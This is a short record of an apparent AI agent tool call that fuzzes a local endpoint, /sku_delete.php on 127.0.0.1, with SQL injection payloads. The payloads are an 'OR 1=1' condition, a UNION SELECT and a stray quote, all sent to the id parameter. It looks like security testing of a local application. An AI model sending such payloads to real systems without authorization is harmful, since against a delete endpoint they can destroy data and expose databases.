# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":3,"packet":"POST /sku_delete.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nid={{params(i)}}","variables":{"i":["1%20OR%201=1","1%20union%20select%201,2,3,4,5,6--%20-","1%27"]}},"identifier":"delete_sqli_probe"}
```

